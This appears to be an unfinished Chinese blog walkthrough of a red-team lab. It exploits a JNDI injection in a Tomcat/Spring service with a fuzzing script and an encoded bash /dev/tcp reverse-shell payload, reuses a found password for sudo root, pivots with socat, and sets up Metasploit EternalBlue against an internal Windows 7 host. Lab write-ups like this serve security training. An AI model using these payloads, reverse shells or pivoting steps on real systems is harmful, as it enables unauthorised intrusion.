---
date: 2026-03-26T12:30:00Z
title : 'ULab-渗透攻击红队靶场二(ing)'
categories:
  - Target Machine
tags:
  - ulab
---

## 信息收集

```bash
$ nmap -p- 192.168.111.20 --min-rate 5000                                 
Starting Nmap 7.98 ( https://nmap.org ) at 2026-03-26 05:23 -0400
Nmap scan report for 192.168.111.20
Host is up (0.11s latency).
Not shown: 65533 closed tcp ports (reset)
PORT      STATE SERVICE
22/tcp    open  ssh
38080/tcp open  unknown

Nmap done: 1 IP address (1 host up) scanned in 15.37 seconds
```

```bash
$ nmap -sVC -O -p 22,38080 192.168.111.20 -oN nmapscan/nmap_tcp
Starting Nmap 7.98 ( https://nmap.org ) at 2026-03-26 05:24 -0400
Nmap scan report for 192.168.111.20
Host is up (0.11s latency).

PORT      STATE SERVICE VERSION
22/tcp    open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 dc:b4:be:ef:d7:cf:a1:b3:84:64:c3:f7:f2:87:c3:7b (RSA)
|   256 49:29:38:a2:bd:a9:14:74:e5:36:cc:46:bc:c4:71:a2 (ECDSA)
|_  256 c7:83:ad:1d:0a:5b:0c:14:d4:93:61:c1:50:10:8e:d9 (ED25519)
38080/tcp open  http    Apache Tomcat (language: en)
|_http-favicon: Spring Java Framework
|_http-title: Site does't have a title (application/json;charset=UTF-8).
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, Linux 5.0 - 5.14, MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 2 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 19.55 seconds
```

```bash
$ feroxbuster -u 'http://192.168.111.20:38080/' -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt --random-agent -x php,html,txt,db,zip,rar -b 404,502 -q
404      GET        1l        4w        -c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter

500      GET        1l        3w      105c http://192.168.111.20:38080/error
405      GET        1l        7w      149c http://192.168.111.20:38080/hello
...
```

这有个 405（Method Not Allowed）的 /hello 页面

我们尝试爆破一下参数

```bash
$ ffuf -u http://192.168.111.20:38080/hello -X POST -d "FUZZ=id" -w /usr/share/wordlists/seclists/Discovery/Web-Content/burp-parameter-names.txt -H "Content-Type: application/x-www-form-urlencoded" -fs 2

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.1.0-dev
________________________________________________

 :: Method           : POST
 :: URL              : http://192.168.111.20:38080/hello
 :: Wordlist         : FUZZ: /usr/share/wordlists/seclists/Discovery/Web-Content/burp-parameter-names.txt
 :: Header           : Content-Type: application/x-www-form-urlencoded
 :: Data             : FUZZ=id
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response size: 2
________________________________________________

:: Progress: [6453/6453] :: Job [1/1] :: 392 req/sec :: Duration: [0:00:17] :: Errors: 0 ::
```

测不出来，而且所有返回值都是 200，根据提示，我们可以知道这是 jndi 的漏洞，我们可以直接写 jndi 的payload测试一下

>这里只能使用 nc 的  
>因为 http 不能回一个符合 jndi 服务的相应，而且server发送的也不是简单的 http 请求


```bash
# session1
$ nc -lnvp 8080
listening on [any] 8080 ...

# session2
$ wfuzz -u http://192.168.111.20:38080/hello -X POST -d "FUZZ=\${jndi:ldap://192.168.111.25:8080/}" -w /usr/share/wordlists/seclists/Discovery/Web-Content/burp-parameter-names.txt --hh 2
...

```

```bash
$ nc -lnvp 8080
listening on [any] 8080 ...
connect to [10.8.0.6] from (UNKNOWN) [192.168.111.20] 49904
0
 `�
```

可以看到有相应的回显，但是不能确定到底是那个回应，因为卡死了

写个脚本进行测试 （记得重新进行 nc 监听）

```python
# exp.py

#!/usr/bin/env python3
import requests
import threading
import queue
import time

# ========== 配置 ==========
URL = "http://192.168.111.20:38080/hello"
WORDLIST = "/usr/share/wordlists/seclists/Discovery/Web-Content/burp-parameter-names.txt"
LDAP_SERVER = "192.168.111.25:8080"
THREADS = 20
TIMEOUT = 5
SLOW_THRESHOLD = 1.0  # 耗时超过此秒数即视为可疑（可调整）
# =========================

results = []
lock = threading.Lock()

def worker(q):
    while True:
        try:
            param = q.get(timeout=1)
        except queue.Empty:
            break
        data = f"{param}=${{jndi:ldap://{LDAP_SERVER}/}}"
        start = time.time()
        try:
            r = requests.post(URL, data=data, timeout=TIMEOUT, headers={"Content-Type": "application/x-www-form-urlencoded"})
            elapsed = time.time() - start
            with lock:
                results.append((param, r.status_code, elapsed))
                # 实时打印（如果慢则标注）
                if elapsed > SLOW_THRESHOLD:
                    print(f"[SLOW] {param:<30} -> {r.status_code}  {elapsed:.2f}s")
                else:
                    print(f"{param:<30} -> {r.status_code}  {elapsed:.2f}s")
        except requests.exceptions.Timeout:
            elapsed = time.time() - start
            with lock:
                results.append((param, "TIMEOUT", elapsed))
                print(f"[TIMEOUT] {param:<30} -> TIMEOUT  {elapsed:.2f}s")
        except Exception as e:
            with lock:
                results.append((param, f"ERROR {e}", 0))
                print(f"[ERROR] {param:<30} -> {e}")
        q.task_done()

# 加载字典
with open(WORDLIST) as f:
    params = [line.strip() for line in f if line.strip()]

print(f"Loaded {len(params)} parameters, {THREADS} threads, timeout={TIMEOUT}s")
q = queue.Queue()
for p in params:
    q.put(p)

threads = []
for _ in range(THREADS):
    t = threading.Thread(target=worker, args=(q,))
    t.daemon = True
    t.start()
    threads.append(t)

q.join()
print("\n=== Done ===")

# 最后汇总慢请求
slow = [r for r in results if isinstance(r[1], int) and r[2] > SLOW_THRESHOLD]
if slow:
    print(f"\nFound {len(slow)} requests slower than {SLOW_THRESHOLD}s:")
    for param, status, elapsed in slow:
        print(f"  {param} -> {status} ({elapsed:.2f}s)")
else:
    print(f"\nNo requests exceeded {SLOW_THRESHOLD}s.")
```

```bash
$ python exp.py >> result

$ cat result | grep TIMEOUT
[TIMEOUT] payload                        -> TIMEOUT  5.11s
```

其实你用 yakit 也行，我这里让 ai 写完调试完我才想到

>JDK 8u191 之后，Java 默认禁止从远程 Codebase 加载类（`com.sun.jndi.ldap.object.trustURLCodebase=false`），传统的 `ldap://.../Exploit` 直接返回引用 URL 的方法会失效。
>
>Tomcat 自带一些可用于反序列化或表达式执行的类（如 `org.apache.naming.factory.BeanFactory`、`org.apache.el.ExpressionFactoryImpl` 等）。
 攻击者通过 LDAP 返回一个特殊的 `Reference`，指向这些 Tomcat 内部的类，利用它们执行恶意 EL 表达式或命令，从而绕过 JDK 的 `trustURLCodebase` 限制。

前面已经扫到是 Tomcat 服务了

![](./img/1.png)

```
payload : YmFzaCAtaSA%252BJiAvZGV2L3RjcC8xOTIuMTY4LjExMS4yNS8xMjM0IDA%252BJjE%253D
```
*此次不能使用 bash -c 然后 "xxxx" 这样的格式*

```bash
root@f541fdc81032:/demo# id
id
uid=0(root) gid=0(root) groups=0(root)
```

## 提权
### TO saul

 翻一下

```bash
root@f541fdc81032:~# cat flag.txt
cat flag.txt
flag{redteam.lab-1}

Congratulations, you got this : saul  Saul123
```

```
sual : Saul123
```

### TO root
```bash
$ ssh saul@192.168.111.20

saul@ubantu:~$ id
uid=1000(saul) gid=1000(saul) 组=1000(saul),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),116(lpadmin),126(sambashare)
```

```bash
saul@ubantu:~$ sudo -l
[sudo] saul 的密码： 
匹配 %2$s 上 %1$s 的默认条目：
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

用户 saul 可以在 ubantu 上运行以下命令：
    (ALL : ALL) ALL
saul@ubantu:~$ 
saul@ubantu:~$ sudo su
root@ubantu:~# id
uid=0(root) gid=0(root) 组=0(root)
```

```bash
root@ubantu:~# ip a
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
2: ens33: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc fq_codel state UP group default qlen 1000
    link/ether 00:50:56:b1:9c:0d brd ff:ff:ff:ff:ff:ff
    inet 192.168.111.20/24 brd 192.168.111.255 scope global noprefixroute ens33
       valid_lft forever preferred_lft forever
    inet6 fe80::250:56ff:feb1:9c0d/64 scope link 
       valid_lft forever preferred_lft forever
3: ens38: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc fq_codel state UP group default qlen 1000
    link/ether 00:50:56:b1:51:6f brd ff:ff:ff:ff:ff:ff
    inet 10.0.1.6/24 brd 10.0.1.255 scope global noprefixroute ens38
       valid_lft forever preferred_lft forever
    inet6 fe80::250:56ff:feb1:516f/64 scope link 
       valid_lft forever preferred_lft forever
4: docker0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP group default 
    link/ether 02:42:46:e9:d5:3f brd ff:ff:ff:ff:ff:ff
    inet 172.17.0.1/16 brd 172.17.255.255 scope global docker0
       valid_lft forever preferred_lft forever
    inet6 fe80::42:46ff:fee9:d53f/64 scope link 
       valid_lft forever preferred_lft forever
6: vethbfd9bdf@if5: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue master docker0 state UP group default 
    link/ether ce:a2:cb:38:61:8b brd ff:ff:ff:ff:ff:ff link-netnsid 1
    inet6 fe80::cca2:cbff:fe38:618b/64 scope link 
       valid_lft forever preferred_lft forever
8: veth9c90a51@if7: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue master docker0 state UP group default 
    link/ether ba:da:ac:b8:87:b7 brd ff:ff:ff:ff:ff:ff link-netnsid 0
    inet6 fe80::b8da:acff:feb8:87b7/64 scope link 
       valid_lft forever preferred_lft forever
       
root@ubantu:~# ./fscan -h 10.0.1.6/24

   ___                              _    
  / _ \     ___  ___ _ __ __ _  ___| | __ 
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <    
\____/     |___/\___|_|  \__,_|\___|_|\_\   
                     fscan version: 1.8.4
start infoscan
(icmp) Target 10.0.1.6        is alive
(icmp) Target 10.0.1.7        is alive
[*] Icmp alive hosts len is: 2
10.0.1.7:445 open
10.0.1.7:139 open
10.0.1.7:135 open
10.0.1.6:22 open
[*] alive ports len is: 4
start vulscan
[*] NetInfo 
[*]10.0.1.7
   [->]win7
   [->]10.0.1.7
   [->]10.0.0.7
[+] MS17-010 10.0.1.7   (Windows 7 Ultimate 7601 Service Pack 1)
已完成 3/4 [-] ssh 10.0.1.6:22 root 123456789 ssh: handshake failed: ssh: unable to authenticate, attempted methods [none password], no supported methods remain 
已完成 3/4 [-] ssh 10.0.1.6:22 root 1q2w3e ssh: handshake failed: ssh: unable to authenticate, attempted methods [none password], no supported methods remain 
已完成 3/4 [-] ssh 10.0.1.6:22 admin P@ssw0rd ssh: handshake failed: ssh: unable to authenticate, attempted methods [none password], no supported methods remain 
已完成 3/4 [-] ssh 10.0.1.6:22 admin a123123 ssh: handshake failed: ssh: unable to authenticate, attempted methods [none password], no supported methods remain 
已完成 4/4
[*] 扫描结束,耗时: 4m41.030621457s

```

这里我选择使用 socat 进行端口转发，此处当然可以选择别的更优秀的闭源程序进行代理，但是我尽量使用开源程序  
也请大家尽量选择拥抱开源社区

```bash
root@ubantu:~# ./socat TCP-LISTEN:7000,fork TCP4:10.0.1.7:445 &
root@ubantu:~# ./socat TCP-LISTEN:7001,fork TCP4:10.0.1.7:135 &
root@ubantu:~# ./socat TCP-LISTEN:7002,fork TCP4:10.0.1.7:139 &
```

```bash
$ msfconsole 
Metasploit tip: Open an interactive Ruby terminal with irb
                                                  
IIIIII    dTb.dTb        _.---._
  II     4'  v  'B   .'"".'/|\`.""'.
  II     6.     .P  :  .' / | \ `.  :
  II     'T;. .;P'  '.'  /  |  \  `.'
  II      'T; ;P'    `. /   |   \ .'
IIIIII     'YvP'       `-.__|__.-'

I love shells --egypt


       =[ metasploit v6.4.112-dev                               ]
+ -- --=[ 2,607 exploits - 1,325 auxiliary - 1,710 payloads     ]
+ -- --=[ 429 post - 49 encoders - 14 nops - 9 evasion          ]

Metasploit Documentation: https://docs.metasploit.com/
The Metasploit Framework is a Rapid7 Open Source Project

msf > search MS17-010

Matching Modules
================

   #   Name                                           Disclosure Date  Rank     Check  Description
   -   ----                                           ---------------  ----     -----  -----------
   0   exploit/windows/smb/ms17_010_eternalblue       2017-03-14       average  Yes    MS17-010 EternalBlue SMB Remote Windows Kernel Pool Corruption
   1     \_ target: Automatic Target                  .                .        .      .
   2     \_ target: Windows 7                         .                .        .      .
   3     \_ target: Windows Embedded Standard 7       .                .        .      .
   4     \_ target: Windows Server 2008 R2            .                .        .      .
   5     \_ target: Windows 8                         .                .        .      .
   6     \_ target: Windows 8.1                       .                .        .      .
   7     \_ target: Windows Server 2012               .                .        .      .
   8     \_ target: Windows 10 Pro                    .                .        .      .
   9     \_ target: Windows 10 Enterprise Evaluation  .                .        .      .
   10  exploit/windows/smb/ms17_010_psexec            2017-03-14       normal   Yes    MS17-010 EternalRomance/EternalSynergy/EternalChampion SMB Remote Windows Code Execution
   11    \_ target: Automatic                         .                .        .      .
   12    \_ target: PowerShell                        .                .        .      .
   13    \_ target: Native upload                     .                .        .      .
   14    \_ target: MOF upload                        .                .        .      .
   15    \_ AKA: ETERNALSYNERGY                       .                .        .      .
   16    \_ AKA: ETERNALROMANCE                       .                .        .      .
   17    \_ AKA: ETERNALCHAMPION                      .                .        .      .
   18    \_ AKA: ETERNALBLUE                          .                .        .      .
   19  auxiliary/admin/smb/ms17_010_command           2017-03-14       normal   No     MS17-010 EternalRomance/EternalSynergy/EternalChampion SMB Remote Windows Command Execution
   20    \_ AKA: ETERNALSYNERGY                       .                .        .      .
   21    \_ AKA: ETERNALROMANCE                       .                .        .      .
   22    \_ AKA: ETERNALCHAMPION                      .                .        .      .
   23    \_ AKA: ETERNALBLUE                          .                .        .      .
   24  auxiliary/scanner/smb/smb_ms17_010             .                normal   No     MS17-010 SMB RCE Detection
   25    \_ AKA: DOUBLEPULSAR                         .                .        .      .
   26    \_ AKA: ETERNALBLUE                          .                .        .      .
   27  exploit/windows/smb/smb_doublepulsar_rce       2017-04-14       great    Yes    SMB DOUBLEPULSAR Remote Code Execution
   28    \_ target: Execute payload (x64)             .                .        .      .
   29    \_ target: Neutralize implant                .                .        .      .


Interact with a module by name or index. For example info 29, use 29 or use exploit/windows/smb/smb_doublepulsar_rce
After interacting with a module you can manually set a TARGET with set TARGET 'Neutralize implant'
```

```bash
msf > use exploit/windows/smb/ms17_010_eternalblue
[*] No payload configured, defaulting to windows/x64/meterpreter/reverse_tcp

msf exploit(windows/smb/ms17_010_eternalblue) > set payload windows/x64/meterpreter/bind_tcp
payload => windows/x64/meterpreter/bind_tcp

msf exploit(windows/smb/ms17_010_eternalblue) > set rhosts 192.168.111.20
rhosts => 192.168.111.20
msf exploit(windows/smb/ms17_010_eternalblue) > set rport 7000
rport => 7000

```

待定，这个地方不知道为什么打不通 哈哈  
感觉有问题





